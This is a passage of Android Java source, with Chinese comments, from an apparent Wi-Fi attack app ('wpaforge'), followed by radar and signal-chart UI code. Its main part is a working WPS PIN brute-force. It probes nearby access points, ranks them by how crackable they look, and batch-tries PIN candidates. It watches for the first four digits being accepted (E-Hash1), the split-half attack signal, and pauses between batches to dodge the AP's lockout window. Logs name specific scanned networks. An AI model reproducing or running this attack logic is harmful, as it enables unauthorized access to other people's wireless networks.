             * 默认跳过 wps_config_methods 不含 KEYPAD/LABEL 的目标。
             *
             * 依据是实测（2026-10-22，每台 3 次采样）：
             *   B227 / B209 / B212（全是 0x2008）→ 0/0/0、202~247ms ×3，全部打不动。
             * 注意它只是「必要不充分」：含 KEYPAD 也不保证能打
             *   （WIFI-8F65 是 0x0380，照样只有 201ms）。
             * 所以我不会拿它反过来证明「能打」—— 能不能打只看体检的实测结果。
             * 想连跳过的也测，点「体检范围」按钮切到全测。
             */
            java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsController.Target> list =
                    new java.util.ArrayList<>();
            int skipped = 0;
            for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target tg : wpsTargetMgr.targets()) {
                // 2026-11-09：跳过判据改用**能力模型**（不再读旧 wpsVerdict 字符串）
                io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability rcap =
                        wpsCapabilityOf(tg);
                String rv = rcap == null ? "" : rcap.verdict;
                if (!wpsReconAll
                        && (io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_NO_PIN.equals(rv)
                        || io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_LOCKED.equals(rv))) {
                    tg.recon = "SKIP";
                    tg.reconDetail = io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_NO_PIN
                            .equals(rv)
                            ? ("config_methods=" + tg.wpsMethods)
                            : L.s("beacon 报 AP Setup Locked", "locked");
                    skipped++;
                    continue;
                }
                list.add(tg);
            }
            // config_methods 不可靠，但可以作为「先测谁」的排序参考：PIN_OK 优先，再按信号
            java.util.Collections.sort(list, (a, b) -> {
                io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability ca = wpsCapabilityOf(a);
                io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability cb = wpsCapabilityOf(b);
                boolean pa = ca != null && io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager
                        .V_PIN_OK.equals(ca.verdict);
                boolean pb = cb != null && io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager
                        .V_PIN_OK.equals(cb.verdict);
                if (pa != pb) return pa ? -1 : 1;
                return b.rssi - a.rssi;
            });
            wpsLog(L.s("[i] 跳过 " + skipped + " 个目标（声明不收外部 PIN / 已锁定），"
                            + "剩下 " + list.size() + " 个待测。",
                    "[i] Skipped " + skipped + "; testing " + list.size() + "."));
            if (!wpsReconAll) {
                wpsLog(L.s("[i] 跳过依据是实测的：0x2008（显示型）的 3 台 × 3 次采样全部打不动。"
                                + "想连它们一起测就点上面的范围按钮。",
                        "[i] Skip is evidence-based: all 0x2008 targets failed 3/3 samples."));
            }
            int ready = 0;
            for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target tg : list) {
                if (wpsCancel) break;
                wpsLog("");
                wpsLog("=== " + tg.ssid + "   " + tg.bssid);
                // 多采几次取最好 —— AP 的 WPS 响应是间歇的，单次会骗人
                io.github.wlmosv_png.wpaforge.wps.WpsController.Result best = null;
                StringBuilder tries = new StringBuilder();
                for (int k = 0; k < WPS_RECON_TRIES && !wpsCancel; k++) {
                    String recSsid = tg.ssid == null || tg.ssid.startsWith("(") ? "" : tg.ssid;
                    io.github.wlmosv_png.wpaforge.wps.WpsController.Result r =
                            io.github.wlmosv_png.wpaforge.wps.WpsController.tryPin(
                                    this, tg.bssid, recSsid, "00000000", WPS_RECON_TRY_SEC);
                    if (tries.length() > 0) tries.append(" / ");
                    tries.append(r.maxAssocMs).append("ms");
                    if (best == null || r.maxAssocMs > best.maxAssocMs) best = r;
                    if (r.isSuccess()) break;
                    if (r.halfPrefixAccepted()) best = r;
                }
                if (best == null) continue;
                tg.recon = classifyRecon(best);
                tg.reconDetail = best.maxAssocMs + "ms " + best.logKind
                        + L.s("  (采样 ", "  (samples ") + tries + ")";
                if (tg.reconReady()) ready++;
                wpsLog("    " + tg.reconLabel(true) + "   最好关联 " + best.maxAssocMs + "ms"
                        + "   日志 " + best.logKind
                        + L.s("   采样: ", "   samples: ") + tries
                        + (best.apLocked == 1 ? "   [AP 已锁定]" : ""));
                if (best.halfPrefixAccepted()) {
                    wpsLog(L.s("    ★ 探测命中判据 —— 目标极可能可破。",
                            "    * Probe tripped the criterion."));
                }
                runOnUiThread(this::renderWpsTargets);
            }
            wpsLog("");
            wpsLog(L.s("[i] 体检结束：" + ready + " / " + list.size()
                            + " 个目标真的在做 WPS，其余不值得投入。",
                    "[i] Recon done: " + ready + " / " + list.size() + " are really doing WPS."));
        } catch (Throwable t) {
            wpsLog("[err] " + t);
        } finally {
            try {
                io.github.wlmosv_png.wpaforge.wps.WpsController.setAutojoin(this, true);
            } catch (Throwable ignored) {
            }
            wpsTaskMgr().workerExited();
            runOnUiThread(() -> {
                refreshWpsButtons();
                renderWpsTargets();
            });
        }
    }

    /** 体检结论分类。 */
    /**
     * 体检结论分类。
     *
     * 判「可打」用的是双条件：**出现过 WPS 会话（km=WPS）** 且 **关联维持 ≥1.5 秒**。
     * 只看关联时长不够 —— 实测有 AP 关联能到 4.8 秒却没进 WPS 交换（那是偶发假象）。
     * 2026-10-22 五次目标 × 三次采样的实测基线：
     *   CMCC-6339  5671/5426/5367ms + M2D  → READY（抖动 <5%，唯一稳的）
     *   B227       0/0/0ms        + NONE   → 无响应
     *   B209/B212  200~247ms      + M2D    → 关联即断
     *   WIFI-8F65  201/201/201ms  + M2D    → 关联即断（注意它 methods 含 KEYPAD 也没用）
     */
    private String classifyRecon(io.github.wlmosv_png.wpaforge.wps.WpsController.Result r) {
        if (r.isSuccess()) return "HIT";
        if (r.apLocked == 1) return "LOCKED";
        if (r.maxAssocMs >= 1500 && r.wpsSession) return "READY";
        if (r.maxAssocMs >= 1500) return "MAYBE";
        if (r.maxAssocMs > 0) return "INSTANT";
        if (r.apIsTalking()) return "WEAK";
        return "NOWPS";
    }

    /**
     * 主按钮三态：开始 / 暂停 / 继续。
     * 有断点（且是同一个目标、且不是从头）时显示「继续」，避免用户以为要重跑一遍。
     */
    private void refreshWpsButtons() {
        if (wpsStartBtn == null) return;
        // 2026-11-09 架构升级：按钮标签/可用性**全部来自 WpsFacade 的按钮矩阵**
        //（由真实任务状态 IDLE/RUNNING/STOPPING/STOPPED/COMPLETED/FAILED 决定），
        // UI 不再自行推断"能不能点"。
        io.github.wlmosv_png.wpaforge.wps.WpsFacade.UiState ui = wpsFacadeState();
        wpsStartBtn.setText(ui.primaryLabel);
        wpsStartBtn.setEnabled(ui.primaryEnabled);
        wpsStartBtn.setAlpha(ui.primaryEnabled ? 1f : 0.5f);
        wpsStopBtn.setText(ui.stopLabel);
        wpsStopBtn.setEnabled(ui.stopEnabled);
        wpsStopBtn.setAlpha(ui.stopEnabled ? 1f : 0.5f);
        if (wpsTargetList != null) {
            for (int i = 0; i < wpsTargetList.getChildCount(); i++) {
                wpsTargetList.getChildAt(i).setEnabled(!wpsTaskMgr().isRunning());
            }
        }
    }

    private String wpsModeLabel(int mode) {
        if (mode >= 0 && mode < WPS_MODE_ZH.length) {
            return L.s(WPS_MODE_ZH[mode], WPS_MODE_EN[mode]);
        }
        return L.s("未知策略", "unknown");
    }

    // ---------------- 历史与证据（只读入口） ----------------

    /** 历史任务与命中（台账的只读入口）。 */
    private void showWpsHistoryDialog() {
        java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsLedger.Task> all = wpsLedger().load();
        StringBuilder sb = new StringBuilder();
        sb.append(io.github.wlmosv_png.wpaforge.wps.WpsLedger.summary(all, true)).append('\n').append('\n');
        int shown = 0;
        for (int i = all.size() - 1; i >= 0 && shown < 20; i--, shown++) {
            io.github.wlmosv_png.wpaforge.wps.WpsLedger.Task t = all.get(i);
            sb.append("· ").append(t.ssid == null || t.ssid.isEmpty() ? "?" : t.ssid)
                    .append("  ").append(t.bssid)
                    .append("   ").append(t.status)
                    .append("   ").append(wpsModeLabel(t.mode))
                    .append("   ").append(L.s("已试 ", "tried ")).append(t.doneCount);
            if (t.hasHit()) {
                sb.append('\n').append("    ★ ")
                        .append(L.s("命中 ", "HIT ")).append(t.hitPin);
                if (t.evidence != null && !t.evidence.isEmpty()) {
                    sb.append('\n').append("    ").append(t.evidence);
                }
            }
            // 纠错审计行（P0-3）：原始判定与修正结果同时可读；纠正后的任务不再显示为命中
            if (t.corrected) {
                sb.append('\n').append("    ⟲ ")
                        .append(L.s("已纠错：", "corrected: "))
                        .append(t.originalVerdict).append(" → ").append(t.correctedVerdict);
                if (t.originalPin != null && !t.originalPin.isEmpty()) {
                    sb.append("  ").append(L.s("原始 PIN ", "orig PIN ")).append(t.originalPin);
                }
                if (t.correctionReason != null && !t.correctionReason.isEmpty()) {
                    sb.append('\n').append("      ").append(t.correctionReason);
                }
            } else if (t.hitVerdict != null && !t.hitVerdict.isEmpty()) {
                sb.append('\n').append("    ").append(t.hitVerdict);
            }
            if (t.endReason != null && !t.endReason.isEmpty()) {
                sb.append('\n').append("    ").append(L.s("结束：", "end: "))
                        .append(t.endReason);
            }
            sb.append('\n');
        }
        if (all.isEmpty()) sb.append(L.s("（还没有历史任务）", "(no tasks yet)"));
        // 追加专项统计（全部来自真实落盘的数据；无数据显示「暂无数据」）
        sb.append('\n').append(L.s("==== 专项统计 ====\n", "==== stats ====\n"))
                .append(wpsStats.detail(L.s("a", "b").equals("a")));
        // 2026-11-09：改用统一组件 NetDialog（滚动大文本），与其它页风格一致
        io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this, L.s("WPS 历史任务", "WPS history"), sb.toString());
    }

    /**
     * 命中证据明细：协议 / 凭据 / 联网三种事实分开看。
     *
     * <p>这是「显示命中却连不上」的对症入口 —— 用户能自己看到
     * 「协议确认了、凭据也交付了，但当时没有 IP」这类真相，
     * 而不是只看到一个「已命中」。
     */
    private void showWpsEvidenceDialog() {
        io.github.wlmosv_png.wpaforge.wps.WpsEngine.Session se = wpsSession;
        io.github.wlmosv_png.wpaforge.wps.WpsLedger.Task lastHit =
                io.github.wlmosv_png.wpaforge.wps.WpsLedger.latestHit(wpsLedger().load());
        StringBuilder sb = new StringBuilder();

        // 三级可信等级：已确认 / 待验证 / 未确认。
        boolean zh = L.s("a", "b").equals("a");
        io.github.wlmosv_png.wpaforge.wps.WpsEngine.Session cur = se;
        if (cur != null && io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_HIT.equals(cur.verdict)) {
            // 本次会话命中：给出可信等级 + 证据摘要 + 缺失证据清单
            String lvl = io.github.wlmosv_png.wpaforge.wps.WpsHitJudge.levelField(cur);
            sb.append(L.s("本次命中 · 可信等级：", "This hit · level: "))
                    .append(io.github.wlmosv_png.wpaforge.wps.WpsHitJudge.levelText(lvl, zh))
                    .append('\n');
            sb.append(io.github.wlmosv_png.wpaforge.wps.WpsEngine.evidenceSummary(cur)).append('\n');
            // 缺失证据（本实现/Android 15 无法提供的如实列出，不伪造）
            java.util.List<String> miss = io.github.wlmosv_png.wpaforge.wps.WpsHitJudge.missing(cur);
            if (!miss.isEmpty()) {
                sb.append(L.s("\n缺失的证据（不能据此判断完整成功）：\n",
                        "\nMissing evidence (full success cannot be confirmed without):\n"));
                for (String m : miss) {
                    sb.append("  · ").append(
                            io.github.wlmosv_png.wpaforge.wps.WpsHitJudge.missingLabel(m, zh))
                            .append('\n');
                }
            }
        } else if (lastHit != null && lastHit.hasHit()) {
            // 历史命中：不得自动升级成已确认 —— 旧记录无本会话观测证据
            sb.append(L.s("本次没有命中。最近一次历史命中（可信等级：待验证，非已确认）：\n",
                    "No hit this run. Latest historical hit (level: pending, not confirmed):\n"));
            sb.append("PIN=").append(lastHit.hitPin).append('\n');
            sb.append("SSID=").append(lastHit.ssid).append("   BSSID=")
                    .append(lastHit.bssid).append('\n');
            if (lastHit.evidence != null && !lastHit.evidence.isEmpty()) {
                sb.append(lastHit.evidence).append('\n');
            } else {
                sb.append(L.s("（该历史命中没有保存原始证据 —— 旧版本只记了 PIN，无法按新标准核实）",
                        "(historical hit has no raw evidence — old version stored only PIN)"));
            }
        } else {
            sb.append(L.s("还没有任何命中记录。", "No hits recorded yet."));
        }

        sb.append(L.s("\n\n可信等级说明：\n"
                        + "· 已确认 = 必要证据完整，能证明结果\n"
                        + "· 待验证 = 观察到相关事件，但还不能证明完整结果\n"
                        + "· 未确认 = 缺少关键证据或无法建立可靠关联\n"
                        + "本机/Android 15 读不到协议终局（WPS-SUCCESS）与凭据存在性，"
                        + "因此即便归属与二次确认都成立，通常也只会到「待验证」。",
                "\n\nLEVELS:\n· confirmed = necessary evidence complete\n"
                        + "· pending = observed but cannot fully prove\n"
                        + "· unconfirmed = missing key evidence\n"
                        + "This device/Android 15 cannot read protocol terminal or credential, "
                        + "so hits usually cap at 'pending'."));
        io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this, L.s("命中证据", "Hit evidence"), sb.toString());
    }

    /**
     * 跑一小批候选。
     *
     * <p><b>返回值的含义</b>：helper 实际**处理过**的候选结果（含 SKIPPED_INVALID）。
     * 调用方必须按它推进游标 —— 不能按请求条数（暂停/预算耗尽时会跳候选）。
     */
    private java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsController.Result> runWpsBatch(
            java.util.List<String> pins) {
        java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsController.Result> none =
                new java.util.ArrayList<>();
        if (pins.isEmpty()) return none;
        // 上一发被拒 / 超时过 → 先停一会儿再发下一批（2026-11-15）
        if (!wpsBackoffWait()) return none;
        wpsLog(L.s("[i] 尝试 ", "[i] trying ") + pins.size()
                + L.s(" 个候选：", " candidates: ") + pins.get(0) + " …");
        java.util.List<io.github.wlmosv_png.wpaforge.wps.WpsController.Result> rs =
                io.github.wlmosv_png.wpaforge.wps.WpsController.batch(
                        this, wpsTargetMgr.selected().bssid, wpsTargetSsidForMatch(), pins,
                        WPS_PER_TRY_SEC, WPS_BATCH_BUDGET,
                        new io.github.wlmosv_png.wpaforge.wps.WpsController.Listener() {
                            @Override
                            public void onLine(String line) {
                            }

                            @Override
                            public void onResult(io.github.wlmosv_png.wpaforge.wps.WpsController.Result r) {
                                // 2026-11-09（P0-2）：取消后**不得**再观察/记账/打日志 ——
                                // 否则"停止"之后仍会新增候选结果与统计。
                                if (wpsCancel) return;
                                /* ---- 1.9.103：接管模式的 early-fail ----
                                 *
                                 * 真机实测：多数国产/运营商 AP 收到 M2D 后立刻
                                 * EAP-FAILURE，从不进入 M3/M4 —— 也就是**不接受外部 PIN**。
                                 * 继续跑 12000 次毫无意义，还会把 AP 越打越锁。
                                 * 拿到这个结论就立刻收工，并把原因写清楚。
                                 */
                                if (io.github.wlmosv_png.wpaforge.wps.WpsProtoLog.Verdict
                                        .ABORT_AFTER_M2D.name().equals(r.proto)) {
                                    wpsCancel = true;
                                    wpsProtoAbort = io.github.wlmosv_png.wpaforge.wps.WpsProtoLog
                                            .Verdict.ABORT_AFTER_M2D.name();
                                    wpsLog(L.s("[结论] 该 AP 不接受外部 PIN 注册"
                                                    + "（M2D 后立即中止，从未进入 M3/M4）—— 已停止，"
                                                    + "继续跑不会有结果",
                                            "[verdict] this AP refuses external PIN enrolment "
                                                    + "(aborts right after M2D) - stopped, "
                                                    + "continuing would be pointless"));
                                } else if (io.github.wlmosv_png.wpaforge.wps.WpsProtoLog.Verdict
                                        .AP_LOCKED.name().equals(r.proto)) {
                                    wpsCancel = true;
                                    wpsProtoAbort = io.github.wlmosv_png.wpaforge.wps.WpsProtoLog
                                            .Verdict.AP_LOCKED.name();
                                    wpsLog(L.s("[结论] 该 AP 的 WPS 已锁定 —— 已停止，"
                                                    + "请等它解锁（或重启路由器）后再试",
                                            "[verdict] AP WPS is locked - stopped; "
                                                    + "wait for it to unlock"));
                                } else if (io.github.wlmosv_png.wpaforge.wps.WpsProtoLog.Verdict
                                        .PREFIX_OK.name().equals(r.proto)) {
                                    /* 前 4 位对上：这是拆半攻击唯一真正想要的信号。
                                     * 必须让用户**看见**它，否则他不知道自己在推进。 */
                                    wpsLog(L.s("[协议] 前 4 位被 AP 接受（E-Hash1 校验通过）："
                                                    + r.pin.substring(0, Math.min(4, r.pin.length())),
                                            "[proto] first 4 digits accepted (E-Hash1 verified): "
                                                    + r.pin.substring(0, Math.min(4, r.pin.length()))));
                                }
                                io.github.wlmosv_png.wpaforge.wps.WpsEngine.observe(wpsSession,
                                        new io.github.wlmosv_png.wpaforge.wps.WpsEngine.Attempt(r));
                                /* 1.9.106：协议卡接线（此前 renderWpsProtoCard 定义了却没人调，
                                 * 于是「走到哪一步」永远停在「等待任务…」）。
                                 * 这里把每条结果的**字段级**协议事实送进仪表盘。 */
                                {
                                    final String fProto = r.proto;
                                    final int fH1 = r.hash1, fH2 = r.hash2;
                                    final boolean fM2d = r.evM2D, fAfter = r.evAfterM2D;
                                    final int fFm = r.protoFailMsg, fFc = r.protoFailCfg;
                                    final boolean fFail = r.protoFailed;
                                    runOnUiThread(() -> renderWpsProtoCard(
                                            fProto, fH1, fH2, fM2d, fAfter, fFail, fFm, fFc));
                                }
                                // 统计：每次结果实时累计并原子落盘（跨进程可恢复）
                                wpsStatsAdd(r.status, r.hitVerdict, r.elapsedMs, r.pin);
                                // 退避（2026-11-15）：被拒 / 超时 → 记一笔，够了就安排暂停。
                                // 记在**结果**上而不是「发出去的次数」上 ——
                                // 发出去但没回来（SKIPPED_INVALID）不算 AP 拒我们。
                                {
                                    long pauseMs = wpsBackoffOrCreate().observe(r.status);
                                    if (pauseMs > 0) {
                                        wpsPauseUntilMs = System.currentTimeMillis() + pauseMs;
                                        wpsLog(L.s("[退避] 上一条 PIN " + r.status + " —— 暂停 "
                                                        + wpsBackoffOrCreate().pauseSec()
                                                        + " 秒再发下一批（规避 AP 的 WPS 锁定窗口；"
                                                        + "可在设置页关掉）",
                                                "[backoff] last PIN was " + r.status + ", pausing "
                                                        + wpsBackoffOrCreate().pauseSec()
                                                        + " s before the next batch"));
                                    }
                                }
                                // 命中/疑似：证据必须写进日志（修复前证据只进日志文件，
                                // App 侧既不显示也不解释）
                                if (r.isSuccess()) {
                                    wpsEvidenceMgr.record(wpsTaskId, r.hitVerdict,
                                            r.hitFacts, r.hitWhy);
                                    /* 2026-12-03 可信边界整改：
                                     * 不再写「已命中（协议确认）」——那是把 helper
                                     * 的自述当成了客观确认。App 无法独立验证任何一项
                                     * 证据（无 root，读不到配置与 supplicant 日志）。
                                     * 现在如实说「helper 报命中，App 复核自洽」，
                                     * 并提示用户自行验证。 */
                                    wpsLog(L.s("★★ helper 报命中（App 复核自洽，非独立验证）：PIN=" + r.pin,
                                            "★★ helper reports HIT (app-consistent, not independently verified): " + r.pin));
                                    wpsLog(L.s("      建议：用这条 PIN 亲自连一次目标网络确认；"
                                                    + "App 无法独立证明它在目标 AP 上成立。",
                                            "      Suggest: try connecting with this PIN yourself; "
                                                    + "the app cannot independently prove it works on the target AP."));
                                    wpsLog("      " + r.hitWhy + "   facts=" + r.hitFacts);
                                } else if (r.isUnverified()) {
                                    wpsEvidenceMgr.record(wpsTaskId, r.hitVerdict,
                                            r.hitFacts, r.hitWhy);
                                    wpsLog(L.s("· 疑似命中（证据不足，已记录、不判命中）：" + r.pin,
                                            "· suspect (recorded, not a hit): " + r.pin));
                                    wpsLog("      " + r.hitWhy);
                                } else if (r.isSuccessWithoutEvidence()) {
                                    /* 2026-12-03：SUCCESS 但证据行没送达。
                                     * 通道故障，不是命中，也不是「密码错」。
                                     * 必须让用户看见，否则会以为工具在空转。 */
                                    wpsLog(L.s("· 证据缺失（helper 报 SUCCESS，但证据行未送达）："
                                                    + r.pin + " —— 不判命中，继续跑",
                                            "· evidence missing (helper said SUCCESS but the "
                                                    + "evidence line never arrived): " + r.pin
                                                    + " — not a hit, continuing"));
                                }
                                boolean wasTalking = wpsSession != null && wpsSession.everWpsSession;
                                boolean wasReal = wpsSession != null && wpsSession.everRealWps;
                                boolean zhR = L.s("a", "b").equals("a");
                                wpsLog("  " + r.pin + "  " + r.label(zhR)
                                        + "  " + r.elapsedMs + "ms"
                                        + (r.wpsSession ? "  [WPS]" : "")
                                        + "  assoc=" + r.assocCount + "/" + r.maxAssocMs + "ms");
                                if (!wasReal && wpsSession != null && wpsSession.everRealWps) {
                                    wpsLog(L.s("  ★★ 真实 WPS 交换确认（关联 "
                                                    + String.format(java.util.Locale.US, "%.1f", r.maxAssocMs / 1000.0)
                                                    + "s）—— 这是有效目标，把候选跑完。",
                                            "  ★★ Real WPS exchange confirmed - valid target, run the list."));
                                } else if (!wasTalking && wpsSession != null && wpsSession.everWpsSession) {
                                    wpsLog(L.s("  · 只看到瞬时关联（" + r.maxAssocMs
                                                    + "ms），该 AP 多半没在等配对。",
                                            "  \u00b7 Only a brief association - AP probably not pairing."));
                                }
                                runOnUiThread(MainActivity.this::refreshWpsProgress);
                            }

                            @Override
                            public boolean isCancelled() {
                                return wpsCancel;
                            }
                        });
        if (wpsCancel) {
            // 已取消：立即返回，不做后续同步（收尾由 runWpsAttack 的 finally 负责）
            return rs;
        }
        if (rs.isEmpty()) {
            wpsLog(L.s("[w] 本批没有返回结果（助手进程可能没起来）",
                    "[w] no results from this batch"));
        }
        wpsTaskSync(rs.isEmpty() ? "" : rs.get(rs.size() - 1).pin,
                rs.isEmpty() ? "" : rs.get(rs.size() - 1).status);
        runOnUiThread(MainActivity.this::refreshWpsProgress);
        return rs;
    }

    /**
     * 观测页 —— Obsidian Amber 重构。
     *
     * <h3>结构（自上而下六段）</h3>
     * <pre>
     *   ① 扫描卡      雷达 + 中心大数字（N 个网络）
     *   ② 侦察入口    局域网设备探测（保留原入口与回调）
     *   ③ 信号分布    柱状图卡
     *   ④ 信道占用    占用条 + 信道建议卡（标题单独一行）
     *   ⑤ 本机已存    一行卡片，点开看详情（回调不变）
     *   ⑥ 发现网络    筛选片（选中态实心琥珀）+ 卡片化列表 / 空状态
     * </pre>
     *
     * <p>数据来源、筛选语义、扫描频率与全部回调**与改版前一致**；这一版只重排布局、
     * 统一配色与尺寸，并把「当前生效的筛选」显示出来（改版前筛选片没有选中态）。
     */
    /**
     * 刷新雷达卡头部：状态文案 + 按钮可用性。
     *
     * <p>三种状态：能扫（按钮可点）／冷却中（按钮变暗，文案给出秒数）／
     * 上次被系统拒（文案说明是"系统限制了频率"，不是软件坏了）。
     */
    private void updateRadarStatus() {
        if (radarStatus == null) return;
        long now = System.currentTimeMillis();
        StringBuilder sb = new StringBuilder();
        long last = scanner == null ? 0 : scanner.lastResultsAt();
        if (last <= 0) {
            sb.append(L.s("正在扫描…", "Scanning\u2026"));
        } else {
            long sec = Math.max(0, (now - last) / 1000);
            sb.append(sec <= 3
                    ? L.s("刚刚更新", "Updated just now")
                    : L.s("最后更新 " + sec + " 秒前", "Updated " + sec + "s ago"));
            if (lastDiff != null && lastDiff.changed()) {
                sb.append(" · ").append(lastDiff.label(" · "));
            }
        }
        String text = sb.toString();
        if (!text.contentEquals(radarStatus.getText())) radarStatus.setText(text);
    }

    /**
     * 雷达图例：五档信号色 + dBm 区间，并说明实心/空心＝2.4G/5G。
     *
     * <p>刻度值不在这里另写一份 —— 从 {@link RadarSweep#ringLabels()} 取，
     * 与盘上画环用的是同一组常量。
     */
    private View radarLegend() {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setPadding(0, px(10), 0, 0);

        /* 图例行（2026-12-05，真机虚拟屏实测修正）。
         *
         * 旧实现是一条 HORIZONTAL 行：「由内到外：」+ 5 个 chip，
         * 每个 chip 都是 WRAP_CONTENT。中文下勉强放下；英文
         * 「Inner to outer: ≥-50 -60 -70 -80 ≤-90」总宽 319dp > 可用 296dp，
         * 于是最右侧的 chip 被压到只剩一个字宽 —— 真机截图里
         * 「≤-90」是竖排的 4 个字符，「Very weak 3」被挤成竖条。
         *
         * 现在拆成两行：第一行说明，第二行放 5 个 chip 各自 weight=1 等分。
         * 这样任何语言下都不会挤成竖条。 */
        String[] labels = RadarSweep.ringLabels();
        int[] colors = RadarSweep.ringColors();

        TextView cap = new TextView(this);
        cap.setText(L.s("由内到外：", "Inner to outer: "));
        cap.setTextSize(AmberTheme.FS_LABEL);
        cap.setTextColor(AmberTheme.TEXT_FAINT);
        box.addView(cap);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams rowLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rowLp.topMargin = px(3);
        // ringLabels() 是按「由外到内」排的（下标 0 = 最外环 = 最弱），
        // 这里**倒着显示**，读序才和「由内到外」的说明对得上
        for (int i = labels.length - 1; i >= 0; i--) {
            LinearLayout chip = legendChip(labels[i], colors[i]);
            LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
            row.addView(chip, clp);
        }
        box.addView(row, rowLp);

        TextView band = new TextView(this);
        band.setText(L.s("● 实心 = 2.4G    ○ 空心 = 5G    圆心 = 信号最强",
                "● filled = 2.4G    ○ hollow = 5G    centre = strongest"));
        band.setTextSize(AmberTheme.FS_LABEL);
        band.setTextColor(AmberTheme.TEXT_FAINT);
        band.setPadding(0, px(5), 0, 0);
        box.addView(band);
        return box;
    }

    /** 图例里的一格：小圆点 + dBm 文字 */
    /** 图例 chip：小圆点 + 标签。返回 LinearLayout 以便调用方设 weight。 */
    private LinearLayout legendChip(String label, int color) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.HORIZONTAL);
        box.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.rightMargin = px(9);
        box.setLayoutParams(lp);

        View dot = new View(this);
        android.graphics.drawable.GradientDrawable g = new android.graphics.drawable.GradientDrawable();
        g.setShape(android.graphics.drawable.GradientDrawable.OVAL);
        g.setColor(color);
        dot.setBackground(g);
        box.addView(dot, new LinearLayout.LayoutParams(px(8), px(8)));

        TextView t = new TextView(this);
        t.setText(label);
        t.setTextSize(AmberTheme.FS_LABEL);
        t.setTextColor(AmberTheme.TEXT_DIM);
        // 单行 + 省略：英文 "Very weak 3" 在小格子里不能被挤成竖条
        t.setSingleLine(true);
        t.setEllipsize(TextUtils.TruncateAt.END);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        tlp.leftMargin = px(4);
        box.addView(t, tlp);
        return box;
    }

    /**
     * 雷达卡的关键数字：频段分布 / 最挤的信道 / 未加密台数。
     *
     * <p>这三个数是**从雷达盘上读不出来、但看盘的人一定会问**的问题：
     * 「几个是 5G 的」「哪条信道最挤」「有几个连密码都没有」。
     */
    private void renderRadarStats(List<NetRecord> nets) {
        if (radarStatsBox == null) return;
        radarStatsBox.removeAllViews();
        int n24 = 0, n5 = 0, open = 0;
        int bestRssi = Integer.MIN_VALUE;
        int[] perChannel = new int[200];
        for (NetRecord r : nets) {
            if (r.is5Ghz) n5++;
            else n24++;
            if (r.security == NetRecord.Security.OPEN || r.security == NetRecord.Security.WEP) open++;
            bestRssi = Math.max(bestRssi, r.rssi);
            if (!r.is5Ghz && r.channel > 0 && r.channel < perChannel.length) perChannel[r.channel]++;
        }
        int busiest = 0, busiestN = 0;
        for (int ch = 1; ch <= 14; ch++) {
            if (perChannel[ch] > busiestN) {
                busiestN = perChannel[ch];
                busiest = ch;
            }
        }
        radarStatsBox.addView(statCell(L.s("2.4G", "2.4G"), n24 + L.s(" 台", "")));
        radarStatsBox.addView(statCell(L.s("5G", "5G"), n5 + L.s(" 台", "")));
        // 这一格最容易被挤爆：去掉「台」这种会顶到边上的字，
        // 数值一律用「ch 6 · 3」的短写法
        radarStatsBox.addView(statCellWide(L.s("最挤", "Busiest"),
                busiestN > 0 ? "ch " + busiest + " \u00b7 " + busiestN : "\u2014"));
        radarStatsBox.addView(statCell(L.s("未加密", "Open"), open + L.s(" 台", "")));
        // **数值不再带单位**（2026-11-21 UI 专项，第三轮截图发现）。
        //
        // 前两版把「-26 dBm」整个放进数值格，1080px 下 5 列均分后
        // 最右列只有 ~166px，`dBm` 被 ellipsize 吃掉，显示成「-26 d…」。
        // 加 margin 反而更挤（第一版被挤成「-29…」）。
        //
        // 标签保持「最强 / Best」（既有契约，ThemeConsistencyTest 钉死），
        // 数值只留「-26」；单位由 dBm 刻度图例（雷达盘下方那行
        // 「≥-50 / -60 / -70 / -80 / ≤-90」）承担，语义完整。
        radarStatsBox.addView(statCell(L.s("最强", "Best"),
                bestRssi == Integer.MIN_VALUE ? "\u2014" : String.valueOf(bestRssi)));
    }

    /** 「最挤」那格再宽一点（内容最长） */
    private View statCellWide(String label, String value) {
        LinearLayout box = (LinearLayout) statCell(label, value);
        LinearLayout.LayoutParams lp = (LinearLayout.LayoutParams) box.getLayoutParams();
        lp.weight = 1.35f;
        return box;
    }

    /**
     * 关键数字的一格：上面小标签、下面数值。
     *
     * <p>**间距用右侧 margin 而不是两侧 padding**（2026-11-21 UI 专项）。
     *
     * <p>第一版给每格加了左右各 6px padding，结果最右列「-29 dBm」被挤成
     * 「-29…」，`dBm` 丢失 —— 截图当场发现，已改回。
     * 现在只在**格与格之间**留 6px（右侧 margin），
     * 首格与末格不额外占空间，5 列在 1080px 下都放得下。
     */
    private View statCell(String label, String value) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams cellLp = new LinearLayout.LayoutParams(0,
